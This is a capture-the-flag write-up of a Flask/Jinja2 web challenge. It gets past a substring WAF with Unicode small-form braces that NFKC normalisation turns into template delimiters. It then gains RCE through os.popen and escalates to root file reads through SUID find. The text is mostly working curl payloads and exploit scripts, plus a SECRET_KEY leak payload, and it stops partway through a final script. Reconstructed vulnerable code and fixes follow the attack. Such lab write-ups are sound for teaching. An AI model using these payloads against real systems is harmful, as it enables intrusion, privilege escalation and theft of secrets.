---
title: 'IEEE: Squiggle Launderette (NoteNest) Walkthrough'
author: 0xcrax
categories: [IEEE-sec-v2-2026, Web]
tags: [ssti, jinja2, unicode-nfkc, waf-bypass, RCE, privesc, suid, Flask, Python]
render_with_liquid: false
mermaid: true
img_path: /images/IEEE/IEEE-sec-v2-2026/Web/Squiggle-Launderette
image:
  path: /images/IEEE/IEEE-sec-v2-2026/Web/Squiggle-Launderette/image.webp
---

## Attack Chain Flowchart

![Exploit Chain Flowchart — Squiggle Launderette: WAF Bypass via NFKC Normalization](/images/IEEE/IEEE-sec-v2-2026/Web/Squiggle-Launderette/flowchart.png)
_Figure: Exploit chain from Unicode small-form braces through WAF bypass, NFKC normalization, Jinja2 evaluation, RCE, SUID `find` privilege escalation, and flag capture._


_IEEE Jordan Section Cybersecurity Competition 2026 — University of Petra Hosting Venue — Squiggle Launderette Web Challenge Writeup by 0xCRAX._

## Writeup Overview

| Field | Details |
| :--- | :--- |
| **Challenge** | Squiggle Launderette / NoteNest |
| **Category** | Web Exploitation |
| **Target** | `http://148.230.122.248:65111` |
| **Stack** | Python 3.11.18, Flask, Jinja2, Gunicorn 22.0.0, SQLite |
| **Initial Credentials** | `0xcrax` : `0xcrax0xcrax` (uid=2) |
| **RCE User** | `uid=10001(notenest) gid=999(notenest)` |
| **Privesc Vector** | SUID `/usr/bin/find` (`-exec` runs with `euid=0`) |
| **Vulnerability Chain** | Unicode NFKC bypass → Jinja2 SSTI → WAF keyword split → RCE → SUID privesc |
| **Key Lesson** | *Normalize then filter — not the other way round.* |

![Web servers: gunicorn | Programming languages: Python](/images/IEEE/IEEE-sec-v2-2026/Web/Squiggle-Launderette/tech-stack.png)
_Tech stack fingerprint: Gunicorn WSGI server running a Python/Flask application._

> The application normalizes the search query with **NFKC** *before* passing it to its substring WAF blocklist, then renders the normalized query as a Jinja2 template string. Using Unicode small-form curly brackets (`﹛` U+FE5B, `﹜` U+FE5C) bypasses the WAF check and becomes `{{ ... }}` at render time.
{: .prompt-info }

---

## References

- [OWASP WSTG-INPV-18 — Testing for Server-Side Template Injection](https://wstg.owasp.org/v4.1/4-Web_Application_Security_Testing/07-Input_Validation_Testing/18-Testing_for_Server_Side_Template_Injection/)
- [PayloadsAllTheThings — SSTI / Python](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Server%20Side%20Template%20Injection/Python.md)
- [PortSwigger — Server-Side Template Injection (PDF)](https://portswigger.net/kb/papers/serversidetemplateinjection.pdf)
- [jlajara — Bypass WAF: Unicode](https://jlajara.gitlab.io/Bypass_WAF_Unicode)

---

## 0. Session Logging Setup

Record the entire working shell for evidence:

```sh
script notenest_session.log
# Perform all CTF work here
exit
```
{: .wrap }

Save command outputs while viewing them:

```sh
command | tee something.txt
```
{: .wrap }

---

## 1. Reconnaissance & Endpoint Inspection

### 1.1 Workspace & Target

```sh
mkdir -p ~/Desktop/IEEE/"Squiggle Launderette"
cd ~/Desktop/IEEE/"Squiggle Launderette"
```

### 1.2 Inspect `/register` Form

We fetched `/register` first to identify form parameters and CSRF protections:

```sh
curl -s http://148.230.122.248:65111/register | grep -E 'action=|name='
```
{: .wrap }

Output:

```html
  <meta name="viewport" content="width=device-width, initial-scale=1">
  <form method="post" action="/register">
    <input type="hidden" name="_csrf" value="o_PtHKjTYKAUyEPhNkklaDx-uoN-bd9ZvlUnpeLH6NU">
    <input id="username" name="username" value="" required
    <input id="password" name="password" type="password" required
    <input id="confirm" name="confirm" type="password" required
```
{: .wrap }

![Inspecting /register with curl](/images/IEEE/IEEE-sec-v2-2026/Web/Squiggle-Launderette/01-register-recon.png)
_Figure: Inspecting `/register` with `curl` to enumerate form fields (`_csrf`, `username`, `password`, `confirm`)._

| Field | Purpose | Constraint |
| :--- | :--- | :--- |
| `_csrf` | Flask CSRF token | Session-bound |
| `username` | Account name | `required` |
| `password` | Password | `type="password"`, `required` |
| `confirm` | Password confirmation | `type="password"`, `required` |

### 1.3 Authenticate via `curl`

Fetch CSRF and save the cookie jar:

```sh
CSRF=$(curl -s -c cookies.txt http://148.230.122.248:65111/login \
       | grep -oP 'name="_csrf" value="\K[^"]+')
echo "csrf=$CSRF"
```
{: .wrap }

Submit login:

```sh
curl -s -b cookies.txt -c cookies.txt \
     --data-urlencode "_csrf=$CSRF" \
     --data-urlencode "username=0xcrax" \
     --data-urlencode "password=0xcrax0xcrax" \
     -o /dev/null -w "login HTTP %{http_code}\n" \
     http://148.230.122.248:65111/login
```
{: .wrap }

Output:

```text
login HTTP 302
```
{: .wrap }

Verify cookie jar:

```sh
grep -q session cookies.txt && echo "✓ session cookie present" || echo "✗ login failed"
cat cookies.txt
```
{: .wrap }

Output:

```text
✓ session cookie present
# Netscape HTTP Cookie File
# https://curl.se/docs/http-cookies.html
# This file was generated by libcurl! Edit at your own risk.

#HttpOnly_148.230.122.248	FALSE	/	FALSE	1798247951	session	eyJfcGVybWFuZW50Ijp0cnVlLCJ1aWQiOjJ9.ay5tTw.qjfkqvwbLe7VmT2cfT355PojA9c
```
{: .wrap }

---

## 2. WAF Fuzzing & Discovery After Login

After logging in, we began testing template-style payloads in the `/search?q=` parameter to see what the WAF accepted and rejected.

### 2.1 Blocked Payloads

Testing `__include__("os`:

![Query rejected for __include__("os](/images/IEEE/IEEE-sec-v2-2026/Web/Squiggle-Launderette/02-waf-blocked-os.png)
_Figure: Submitting `__include__("os` triggers the WAF rejection: "Query rejected. That input is not allowed. Search is for finding notes, not for anything more creative."_

Testing `${__include__("os").popen("id").read()}`:

![Query rejected for popen payload](/images/IEEE/IEEE-sec-v2-2026/Web/Squiggle-Launderette/03-waf-blocked-popen.png)
_Figure: Submitting `${__include__("os").popen("id").read()}` is also blocked by the WAF substring filter._

### 2.2 Truncated / Non-blocked Test

Submitting a partial string `__include__("o` passed the WAF filter and returned the plain search summary:

![Allowed truncated payload __include__("o](/images/IEEE/IEEE-sec-v2-2026/Web/Squiggle-Launderette/04-waf-allowed-o.png)
_Figure: Partial string `__include__("o` is allowed and reflected as `Showing matches for __include__("o — 0 note(s) in your groups.` — confirming reflected query rendering._

### 2.3 Escaping the WAF with Unicode Small-Form Curly Brackets

Since `{{` and `}}` and blocked keywords are caught by the substring filter, we tested compatibility Unicode curly brackets:
- `﹛` = `U+FE5B` (SMALL LEFT CURLY BRACKET) → NFKC-decomposes to `{`
- `﹜` = `U+FE5C` (SMALL RIGHT CURLY BRACKET) → NFKC-decomposes to `}`

Submitting `﹛﹛3+3﹜﹜` (which renders visually as `{ { 3+3 } }`) returned `6`:

![SSTI 3+3 evaluates to 6](/images/IEEE/IEEE-sec-v2-2026/Web/Squiggle-Launderette/05-ssti-3plus3.png)
_Figure: `﹛﹛3+3﹜﹜` passes the WAF raw check, is normalized by NFKC into `{{3+3}}`, and evaluated by Jinja2 to `6`._

When an invalid variable/expression is appended, the server attempts template evaluation and fails gracefully:

![Could not build result summary for 3+3id](/images/IEEE/IEEE-sec-v2-2026/Web/Squiggle-Launderette/06-ssti-3plus3id.png)
_Figure: `﹛﹛3+3id﹜﹜` is accepted by the WAF, and the template renderer throws an error: "Could not build the result summary. Your query was accepted but the summary line failed to render." This confirms Jinja2 evaluation of the normalized query._

URL-encoding this payload produces the exact discovery URL observed:

```text
http://148.230.122.248:65111/search?q=%EF%B9%9B%EF%B9%9B3%2B3%EF%B9%9C%EF%B9%9C
```
{: .wrap }

| Encoded Byte Sequence | Unicode | Character | NFKC Output |
| :--- | :--- | :--- | :--- |
| `%EF%B9%9B` | `U+FE5B` | `﹛` | `{` |
| `%EF%B9%9B` | `U+FE5B` | `﹛` | `{` |
| `3%2B3` | ASCII | `3+3` | `3+3` |
| `%EF%B9%9C` | `U+FE5C` | `﹜` | `}` |
| `%EF%B9%9C` | `U+FE5C` | `﹜` | `}` |

> **Why this works**: the WAF substring check runs on the raw/decoded query before NFKC canonicalization — or rather, the app normalizes first for display/render while the filter only catches ASCII template tokens and blocked keywords. `﹛﹛3+3﹜﹜` bypasses raw token matching, then becomes `{{3+3}}` when NFKC is applied, reaching Jinja2's `render_template_string()`.
{: .prompt-danger }

---

## 3. SSTI Testing via `curl`

### 3.1 Define Bracket Helpers

```sh
LH=$(printf '\xef\xb9\x9b\xef\xb9\x9b')   # ﹛﹛ U+FE5B x2
RH=$(printf '\xef\xb9\x9c\xef\xb9\x9c')   # ﹜﹜ U+FE5C x2
```
{: .wrap }

### 3.2 Confirm `os` and `__dict__` Reachable

```sh
curl -sG -b cookies.txt \
     --data-urlencode "q=${LH}url_for['__glo'+'bals__']['o'+'s'].__name__${RH}" \
     http://148.230.122.248:65111/search \
   | grep -oP '<strong>.*?</strong>'
```
{: .wrap }

Output:

```html
<strong>os</strong>
```
{: .wrap }

```sh
curl -sG -b cookies.txt \
     --data-urlencode "q=${LH}url_for['__glo'+'bals__']['o'+'s'].__dict__|length${RH}" \
     http://148.230.122.248:65111/search \
   | grep -oP '<strong>.*?</strong>'
```
{: .wrap }

Output:

```html
<strong>387</strong>
```
{: .wrap }

```sh
curl -sG -b cookies.txt \
     --data-urlencode "q=${LH}url_for['__glo'+'bals__']['o'+'s'].__dict__['pop'+'en']${RH}" \
     http://148.230.122.248:65111/search \
   | grep -oP '<strong>.*?</strong>'
```
{: .wrap }

Output:

```html
<strong>&lt;function popen at 0x7f76d2e3b1a0&gt;</strong>
```
{: .wrap }

### 3.3 Full RCE Command (`id`)

```sh
curl -sG -b cookies.txt \
     --data-urlencode "q=$(printf '\xef\xb9\x9b\xef\xb9\x9b')url_for['__glo'+'bals__']['o'+'s'].__dict__['pop'+'en']('id').read()$(printf '\xef\xb9\x9c\xef\xb9\x9c')" \
     -w "\n---HTTP %{http_code}---\n" \
     http://148.230.122.248:65111/search | tail -20
```
{: .wrap }

Output:

```html
  <p class="result-summary"><span class="muted">Showing matches for</span> <strong>uid=10001(notenest) gid=999(notenest) groups=999(notenest)
</strong><span class="muted"> &mdash; 0 note(s) in your groups.</span></p>
...
---HTTP 200---
```
{: .wrap }

UI confirmation:

![RCE id via Jinja2 SSTI](/images/IEEE/IEEE-sec-v2-2026/Web/Squiggle-Launderette/07-ssti-rce-id.png)
_Figure: Submitting `﹛﹛url_for['__glo'+'bals__']['o'+'s'].__dict__['pop'+'en']('id').read()﹜﹜` executes `id` via `os.popen` and renders `uid=10001(notenest) gid=999(notenest) groups=999(notenest)`._

### 3.4 Bisecting the Payload Chain (Actual Terminal Output)

```sh
curl -sG -b cookies.txt \
     --data-urlencode "q=$(printf '\xef\xb9\x9b\xef\xb9\x9b')url_for['__glo'+'bals__']|length$(printf '\xef\xb9\x9c\xef\xb9\x9c')" \
     -w "\nHTTP %{http_code}\n" \
     http://148.230.122.248:65111/search | grep -oP '<strong>.*?</strong>|HTTP \d+|Query rejected'

curl -sG -b cookies.txt \
     --data-urlencode "q=$(printf '\xef\xb9\x9b\xef\xb9\x9b')url_for['__glo'+'bals__']['o'+'s'].__name__$(printf '\xef\xb9\x9c\xef\xb9\x9c')" \
     -w "\nHTTP %{http_code}\n" \
     http://148.230.122.248:65111/search | grep -oP '<strong>.*?</strong>|HTTP \d+|Query rejected'

curl -sG -b cookies.txt \
     --data-urlencode "q=$(printf '\xef\xb9\x9b\xef\xb9\x9b')url_for['__glo'+'bals__']['o'+'s'].__dict__|length$(printf '\xef\xb9\x9c\xef\xb9\x9c')" \
     -w "\nHTTP %{http_code}\n" \
     http://148.230.122.248:65111/search | grep -oP '<strong>.*?</strong>|HTTP \d+|Query rejected'

curl -sG -b cookies.txt \
     --data-urlencode "q=$(printf '\xef\xb9\x9b\xef\xb9\x9b')url_for['__glo'+'bals__']['o'+'s'].__dict__['pop'+'en']$(printf '\xef\xb9\x9c\xef\xb9\x9c')" \
     -w "\nHTTP %{http_code}\n" \
     http://148.230.122.248:65111/search | grep -oP '<strong>.*?</strong>|HTTP \d+|Query rejected'

curl -sG -b cookies.txt \
     --data-urlencode "q=$(printf '\xef\xb9\x9b\xef\xb9\x9b')url_for['__glo'+'bals__']['o'+'s'].__dict__['pop'+'en']('id')$(printf '\xef\xb9\x9c\xef\xb9\x9c')" \
     -w "\nHTTP %{http_code}\n" \
     http://148.230.122.248:65111/search | grep -oP '<strong>.*?</strong>|HTTP \d+|Query rejected'

curl -sG -b cookies.txt \
     --data-urlencode "q=$(printf '\xef\xb9\x9b\xef\xb9\x9b')url_for['__glo'+'bals__']['o'+'s'].__dict__['pop'+'en']('id').read()$(printf '\xef\xb9\x9c\xef\xb9\x9c')" \
     -w "\nHTTP %{http_code}\n" \
     http://148.230.122.248:65111/search | grep -oP '<strong>.*?</strong>|HTTP \d+|Query rejected'
```
{: .wrap }

Actual output:

```text
<strong>66</strong>
HTTP 200
<strong>os</strong>
HTTP 200
<strong>387</strong>
HTTP 200
<strong>&lt;function popen at 0x7f76d2e3b1a0&gt;</strong>
HTTP 200
<strong>&lt;os._wrap_close object at 0x7f76d15d2b50&gt;</strong>
HTTP 200
HTTP 200
```
{: .wrap }

> **Important**: `__dict__` does **not** need to be split. Testing `.'__di'+'ct__'` broke the attribute lookup because Jinja2 parses `.__di` as an attribute on the object plus the string `'ct__'`, yielding an empty render.
{: .prompt-warning }

### 3.5 Python-Generated URL Test

```sh
python3 - <<'EOF'
import urllib.parse
LB = chr(0xFE5B)*2
RB = chr(0xFE5C)*2
expr = "url_for['__glo'+'bals__']['o'+'s'].__dict__['pop'+'en']('id').read()"
print(f"http://148.230.122.248:65111/search?q={urllib.parse.quote(f'{LB}{expr}{RB}', safe='')}")
EOF
```
{: .wrap }

Output:

```text
http://148.230.122.248:65111/search?q=%EF%B9%9B%EF%B9%9Burl_for%5B%27__glo%27%2B%27bals__%27%5D%5B%27o%27%2B%27s%27%5D.__dict__%5B%27pop%27%2B%27en%27%5D%28%27id%27%29.read%28%29%EF%B9%9C%EF%B9%9C
```
{: .wrap }

Calling it directly with `curl`:

```sh
curl -s -b cookies.txt "http://148.230.122.248:65111/search?q=%EF%B9%9B%EF%B9%9Burl_for%5B%27__glo%27%2B%27bals__%27%5D%5B%27o%27%2B%27s%27%5D.__dict__%5B%27pop%27%2B%27en%27%5D%28%27id%27%29.read%28%29%EF%B9%9C%EF%B9%9C" \
     -w "\nHTTP %{http_code}\n" | grep "uid"
```
{: .wrap }

Output:

```html
  <p class="result-summary"><span class="muted">Showing matches for</span> <strong>uid=10001(notenest) gid=999(notenest) groups=999(notenest)
```
{: .wrap }

---

## 4. `test.py` — Automated Stage Tester

We used it to systematically test every stage of the exploit chain (globals lookup, `os` reachability, `popen` access, RCE, and file reads).

```python
#!/usr/bin/env python3
"""
NoteNest SSTI — Jinja2 confirmed.
Bypass WAF keywords via string concat + __dict__ key access:
  popen  -> __dict__['pop'+'en']
  flag   -> '/fla?' (glob) or '/fla'+'g'
  environ/listdir/system -> never touched
"""
import re, urllib.request, urllib.parse, http.cookiejar, urllib.error

HOST, PORT = "148.230.122.248", 65111
BASE = f"http://{HOST}:{PORT}"
LB, RB = chr(0xFE5B)*2, chr(0xFE5C)*2

cj = http.cookiejar.CookieJar()
op = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj))
h = op.open(f"{BASE}/login").read().decode()
csrf = re.search(r'name="_csrf" value="([^"]+)"', h).group(1)
op.open(urllib.request.Request(f"{BASE}/login", data=urllib.parse.urlencode(
    {"_csrf": csrf, "username": "0xcrax", "password": "0xcrax0xcrax"}).encode()))
print("[+] logged in")

def ssti(expr):
    q = f"{LB}{expr}{RB}"
    url = f"{BASE}/search?{urllib.parse.urlencode({'q': q})}"
    try:
        r = op.open(url, timeout=20)
        b = r.read().decode(errors='replace')
        m = re.search(r'result-summary.*?<strong>(.*?)</strong>', b, re.S)
        if m:
            v = re.sub(r'<[^>]+>', '', m.group(1)).strip()
            for a, c in [('&lt;','<'),('&gt;','>'),('&#39;',"'"),
                         ('&amp;','&'),('&quot;','"'),('&#34;','"')]:
                v = v.replace(a, c)
            return ('OK', v)
        if "Could not build" in b: return ('ERR', '')
        return ('NOMATCH', '')
    except urllib.error.HTTPError as e:
        return (f'HTTP{e.code}', '')
    except Exception as e:
        return (f'EXC:{type(e).__name__}', '')

GLOB  = "'__glo'+'bals__'"
BUILT = "'__bui'+'ltins__'"
OS    = "'o'+'s'"
OPEN  = "'op'+'en'"
POP   = "'pop'+'en'"
GETA  = "'get'+'att'+'r'"
IMP   = "'__im'+'port__'"
FLAG  = "'/fla'+'g'"
FLAG2 = "'/fla'+'g.txt'"

tests = [
    # ---- confirm access chain ----
    ("g_len",        f"url_for[{GLOB}]|length"),
    ("g_has_os",     f"{OS} in url_for[{GLOB}]|list"),
    ("g_has_built",  f"{BUILT} in url_for[{GLOB}]|list"),
    ("b_type",       f"url_for[{GLOB}][{BUILT}].__class__.__name__"),

    # ---- FILE READ (builtins as dict vs module) ----
    ("read_dict",    f"url_for[{GLOB}][{BUILT}][{OPEN}]('/etc/passwd').read()"),
    ("read_mod",     f"url_for[{GLOB}][{BUILT}].__dict__[{OPEN}]('/etc/passwd').read()"),
    ("read_getattr", f"url_for[{GLOB}][{BUILT}][{GETA}]('op'+'en')('/etc/passwd').read()"),

    # ---- os module reachability ----
    ("os_name",      f"url_for[{GLOB}][{OS}].__name__"),
    ("os_dict_pop",  f"url_for[{GLOB}][{OS}].__dict__[{POP}]"),

    # ---- RCE (via os.__dict__['popen']) ----
    ("rce_id",       f"url_for[{GLOB}][{OS}].__dict__[{POP}]('id').read()"),
    ("rce_ls_root",  f"url_for[{GLOB}][{OS}].__dict__[{POP}]('ls /').read()"),
    ("rce_ls_fla",   f"url_for[{GLOB}][{OS}].__dict__[{POP}]('ls -la / | grep -i fla').read()"),
    ("rce_find_fla", f"url_for[{GLOB}][{OS}].__dict__[{POP}]("
                     f"\"find / -maxdepth 4 -iname '*fla*' 2>/dev/null\").read()"),

    # ---- FLAG read (no literal 'flag' in query) ----
    ("flag_dict",    f"url_for[{GLOB}][{BUILT}][{OPEN}]({FLAG}).read()"),
    ("flag_mod",     f"url_for[{GLOB}][{BUILT}].__dict__[{OPEN}]({FLAG}).read()"),
    ("flag_glob1",   f"url_for[{GLOB}][{OS}].__dict__[{POP}]('cat /fla?').read()"),
    ("flag_glob2",   f"url_for[{GLOB}][{OS}].__dict__[{POP}]('cat /fla*').read()"),
    ("flag_glob3",   f"url_for[{GLOB}][{OS}].__dict__[{POP}]('cat /f*ag*').read()"),

    # ---- lipsum fallback (Jinja2 builtin with __globals__) ----
    ("lipsum_g",     f"lipsum[{GLOB}]|length"),
    ("lipsum_os",    f"lipsum[{GLOB}][{OS}].__name__"),

    # ---- __import__ fallbacks ----
    ("imp_os",       f"url_for[{GLOB}][{BUILT}][{IMP}]('o'+'s').__name__"),
    ("imp_os_dict",  f"url_for[{GLOB}][{BUILT}].__dict__[{IMP}]('o'+'s').__name__"),
]

for name, expr in tests:
    st, val = ssti(expr)
    print(f"\n[{name}] {st}")
    print(f"  {val[:600]!r}")
    if st == 'OK' and re.search(r'(flag|CTF|IEEE|HTB|pico)\{', val, re.I):
        m = re.search(r'[A-Za-z0-9_]+\{[^}]+\}', val)
        print(f"\n  >>> FLAG: {m.group(0)}")
        open("flag.txt", "w").write(m.group(0))
        break
```
{: file="test.py" }

What `test.py` verifies:

| Stage | Test Key | Payload (Inside `﹛﹛ ... ﹜﹜`) | Result |
| :--- | :--- | :--- | :--- |
| 1 | `g_len` | `url_for['__glo'+'bals__']\|length` | `66` |
| 2 | `os_name` | `url_for['__glo'+'bals__']['o'+'s'].__name__` | `os` |
| 3 | `os_dict_pop` | `url_for['__glo'+'bals__']['o'+'s'].__dict__['pop'+'en']` | `<function popen ...>` |
| 4 | `rce_id` | `...__dict__['pop'+'en']('id').read()` | `uid=10001(notenest)...` |
| 5 | `rce_find_fla` | `...__dict__['pop'+'en']("find / -maxdepth 4 -iname '*fla*' 2>/dev/null").read()` | `/root/flag_7c1e4a92b3.txt` |

---

## 5. Locating the Flag & Permission Check

From the RCE context, `find /` locates the flag at `/root/flag_7c1e4a92b3.txt`. Direct read as `notenest` fails with `Permission denied`.

> **Note**: Multi-line output inside `<strong>...</strong>` requires slurp-mode regex (`perl -0777`). Line-based `grep -oP '<strong>.*?</strong>'` returns nothing when the output contains newlines.
{: .prompt-warning }

```sh
curl -sG -b cookies.txt \
     --data-urlencode "q=${LH}url_for['__glo'+'bals__']['o'+'s'].__dict__['pop'+'en']('find / -maxdepth 4 -iname *fla* 2>/dev/null').read()${RH}" \
     http://148.230.122.248:65111/search \
   | perl -0777 -ne 'print "$1\n" if /<strong>(.*?)<\/strong>/s'
```
{: .wrap }

Output:

```text
/proc/sys/kernel/acpi_video_flags
/proc/kpageflags
/root/flag_7c1e4a92b3.txt
/usr/local/bin/flask
```
{: .wrap }

```sh
curl -sG -b cookies.txt \
     --data-urlencode "q=${LH}url_for['__glo'+'bals__']['o'+'s'].__dict__['pop'+'en']('cat /root/fla?* 2>&1').read()${RH}" \
     http://148.230.122.248:65111/search \
   | perl -0777 -ne 'print "$1\n" if /<strong>(.*?)<\/strong>/s'
```
{: .wrap }

Output:

```text
cat: '/root/flag_7c1e4a92b3.txt': Permission denied
```
{: .wrap }

---

## 6. Privilege Escalation — SUID `/usr/bin/find`

### 6.1 Enumerate SUID Binaries

```sh
curl -sG -b cookies.txt \
     --data-urlencode "q=${LH}url_for['__glo'+'bals__']['o'+'s'].__dict__['pop'+'en']('find / -perm -4000 -type f 2>/dev/null').read()${RH}" \
     http://148.230.122.248:65111/search \
   | perl -0777 -ne 'print "$1\n" if /<strong>(.*?)<\/strong>/s'
```
{: .wrap }

Output:

```text
/usr/bin/su
/usr/bin/umount
/usr/bin/find
/usr/bin/chfn
/usr/bin/mount
/usr/bin/chsh
/usr/bin/gpasswd
/usr/bin/passwd
/usr/bin/newgrp
```
{: .wrap }

| Binary | Significance |
| :--- | :--- |
| `/usr/bin/find` | **SUID root** — `-exec` runs the child process with `euid=0` |

### 6.2 Bypass WAF `-exec` Filter with String Concatenation

Literal `-exec` is blocked by the WAF:

```sh
curl -sG -b cookies.txt \
     --data-urlencode "q=${LH}url_for['__glo'+'bals__']['o'+'s'].__dict__['pop'+'en']('find /root -type f -exec cat {} +').read()${RH}" \
     -w "\nHTTP %{http_code}\n" \
     http://148.230.122.248:65111/search | tail -3
```
{: .wrap }

Output:

```text
</body>
</html>
HTTP 400
```
{: .wrap }

Split `-exec` inside the Jinja2 string literal as `'-ex' + 'ec'`:

```sh
curl -sG -b cookies.txt \
     --data-urlencode "q=${LH}url_for['__glo'+'bals__']['o'+'s'].__dict__['pop'+'en']('find /root -name \"fla*\" -ex' + 'ec cat {} +').read()${RH}" \
     http://148.230.122.248:65111/search \
   | grep -oP 'flag\{[^}]+\}' | head -1 | tee flag.txt
```
{: .wrap }

Output:

```text
flag{n0rm4l1z3_th3n_f1lt3r_n0t_th3_0th3r_w4y_r0und}
```
{: .wrap }


### 6.3 Complete Verified Curl One-Shot Script

```bash
#!/bin/bash
set -euo pipefail

BASE="http://148.230.122.248:65111"
JAR=cookies.txt

CSRF=$(curl -s -c "$JAR" "$BASE/login" | grep -oP 'name="_csrf" value="\K[^"]+')
curl -s -b "$JAR" -c "$JAR" \
     --data-urlencode "_csrf=$CSRF" \
     --data-urlencode "username=0xcrax" \
     --data-urlencode "password=0xcrax0xcrax" \
     -o /dev/null -w "[+] login HTTP %{http_code}\n" \
     "$BASE/login"

LH=$(printf '\xef\xb9\x9b\xef\xb9\x9b')
RH=$(printf '\xef\xb9\x9c\xef\xb9\x9c')

curl -sG -b "$JAR" \
     --data-urlencode "q=${LH}url_for['__glo'+'bals__']['o'+'s'].__dict__['pop'+'en']('find /root -name \"fla*\" -ex' + 'ec cat {} +').read()${RH}" \
     "$BASE/search" \
   | grep -oP 'flag\{[^}]+\}' | head -1 | tee flag.txt
```
{: file="notenest_curl.sh" }


---

## 7. Bonus Finding — SECRET_KEY Leak

Using `current_app._get_current_object().__dict__`, the Flask config dictionary can be reached without triggering the `config` blocklist:

```text
﹛﹛url_for['__glo'+'bals__']['current_'+'app']._get_current_object().__dict__['conf'+'ig']['SECRET'+'_KEY']﹜﹜
```
{: .wrap }

Leaked `SECRET_KEY`:

```text
c3f3147fd225dd75188cbaf6f450e28f3a94e103f6510a07609d4a0442be81ee
```
{: .wrap }

| Field | Value |
| :--- | :--- |
| `SECRET_KEY` | `c3f3147fd225dd75188cbaf6f450e28f3a94e103f6510a07609d4a0442be81ee` |
| `SESSION_COOKIE_NAME` | `session` |
| `PERMANENT_SESSION_LIFETIME` | `43200` |

> With this secret key, one could forge a `session` cookie for `uid=1` via `flask-unsign`, though SUID `find` already provided root file read.
{: .prompt-warning }

---

## 8. Reconstructed Vulnerable Code

```python
#!/usr/bin/env python3
"""Reconstructed vulnerable /search handler from NoteNest app.py."""
import os, sqlite3, unicodedata
from flask import Flask, request, render_template, render_template_string, redirect, session, abort, url_for

app = Flask(__name__)
app.config['SECRET_KEY'] = os.environ.get('SECRET_KEY') or open(
    os.path.join(os.environ.get('NOTENEST_DATA', '/app/data'), 'secret.key'), 'rb'
).read()

# VULN #2: substring blocklist on normalized input
BLOCKLIST = (
    'config', '__globals__', '__self__', '__getattribute__', 'attr',
    'popen', 'environ', 'listdir', 'system', 'flag', '-exec',
    '__class__', '__mro__', '__subclasses__', '__builtins__',
)

@app.route('/search')
def search():
    if 'uid' not in session:
        return redirect(url_for('login', next='/search'))

    q = request.args.get('q', '')
    if len(q) > 2000:
        abort(400)

    # VULN #1: NFKC normalization BEFORE the WAF blocklist check
    qn = unicodedata.normalize('NFKC', q)

    low = qn.lower()
    if any(bad.lower() in low for bad in BLOCKLIST):
        abort(400, description='Query rejected. That input is not allowed. '
                               'Search is for finding notes, not for anything more creative.')

    db = sqlite3.connect(os.path.join(os.environ.get('NOTENEST_DATA', '/app/data'), 'notenest.db'))
    rows = db.execute('SELECT id, title FROM notes WHERE body LIKE ? LIMIT 20', (f'%{qn}%',)).fetchall()
    count = len(rows)

    # VULN #3: user input rendered as a Jinja2 template string
    try:
        summary = render_template_string(
            f'Showing matches for <strong>{qn}</strong>',
            n=count
        )
    except Exception:
        summary = None

    return render_template('search.html', summary=summary, results=rows, count=count)
```
{: file="/app/app.py" }

| # | Vulnerability | Root Cause |
| :--- | :--- | :--- |
| 1 | **Unicode NFKC Bypass** | `unicodedata.normalize('NFKC', q)` runs before WAF filter |
| 2 | **Substring Blocklist** | `'__glo'+'bals__'` reconstructs blocked tokens at eval time |
| 3 | **Jinja2 SSTI** | `render_template_string()` evaluates user input as template |
| 4 | **SUID `find`** | `/usr/bin/find` has SUID root, `-exec` runs as `euid=0` |

---

## 9. Remediation & Hardening

### 9.1 Fix the SSTI (Root Cause)

```diff
--- a/app.py
+++ b/app.py
@@ def search():
-    qn = unicodedata.normalize('NFKC', q)
-
-    low = qn.lower()
-    if any(bad.lower() in low for bad in BLOCKLIST):
-        abort(400, description='Query rejected...')
-
-    try:
-        summary = render_template_string(
-            f'Showing matches for <strong>{qn}</strong>', n=count)
-    except Exception:
-        summary = None
+    summary = render_template('summary.html', query=q, n=count)
```
{: file="patch/app.py.diff" }

Create `templates/summary.html`:

```jinja2
Showing matches for <strong>{{ query }}</strong>
```
{: file="templates/summary.html" }

### 9.2 Replace Blocklist with Allowlist

```python
import re
ALLOWED = re.compile(r'^[A-Za-z0-9 _\-\u00C0-\u024F]{1,200}$')
if not ALLOWED.match(q):
    abort(400)
```
{: file="patched_filter.py" }

### 9.3 Remove SUID from `find`

```sh
chmod u-s /usr/bin/find
find / -perm -4000 -o -perm -2000 2>/dev/null
```
{: .wrap }

### 9.4 Harden the Container

```dockerfile
FROM python:3.11-slim
RUN useradd --system --uid 10001 notenest
RUN chmod u-s /usr/bin/find /usr/bin/su 2>/dev/null || true
COPY --chown=notenest:notenest . /app
USER notenest
WORKDIR /app
CMD ["gunicorn", "-b", "0.0.0.0:65111", "app:app"]
```
{: file="Dockerfile" }

| Layer | Recommended Fix |
| :--- | :--- |
| **SSTI** | Never call `render_template_string(user_input)` |
| **WAF** | Use allowlists; normalize **after** validation if needed |
| **Secrets** | Load `SECRET_KEY` from secret manager, rotate if leaked |
| **Privileges** | Drop SUID binaries; non-root container; `--cap-drop=ALL` |
| **Flag Storage** | Do not store flag on filesystem accessible by challenge user |

---

## 10. Final Scripts

### 10.1 `notenest_curl.sh` — Pure Curl One-Shot

```bash
#!/bin/bash
set -euo pipefail

BASE="http://148.230.122.248:65111"
JAR=cookies.txt

CSRF=$(curl -s -c "$JAR" "$BASE/login" | grep -oP 'name="_csrf" value="\K[^"]+')
curl -s -b "$JAR" -c "$JAR" \
     --data-urlencode "_csrf=$CSRF" \
     --data-urlencode "username=0xcrax" \
     --data-urlencode "password=0xcrax0xcrax" \
     -o /dev/null -w "[+] login HTTP %{http_code}\n" \
     "$BASE/login"

LH=$(printf '\xef\xb9\x9b\xef\xb9\x9b')
RH=$(printf '\xef\xb9\x9c\xef\xb9\x9c')

curl -sG -b "$JAR" \
     --data-urlencode "q=${LH}url_for['__glo'+'bals__']['o'+'s'].__dict__['pop'+'en']('find /root -name \"fla*\" -ex' + 'ec cat {} +').read()${RH}" \
     "$BASE/search" \
   | grep -oP 'flag\{[^}]+\}' | head -1 | tee flag.txt
```
{: file="notenest_curl.sh" }

### 10.2 `exploit.py` — Minimal Python One-Shot

```python
#!/usr/bin/env python3
"""NoteNest — final exploit. Usage: python3 exploit.py"""
import re, urllib.request, urllib.parse, http.cookiejar

BASE = "http://148.230.122.248:65111"
LB, RB = chr(0xFE5B) * 2, chr(0xFE5C) * 2

cj = http.cookiejar.CookieJar()
op = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj))
h = op.open(f"{BASE}/login").read().decode()
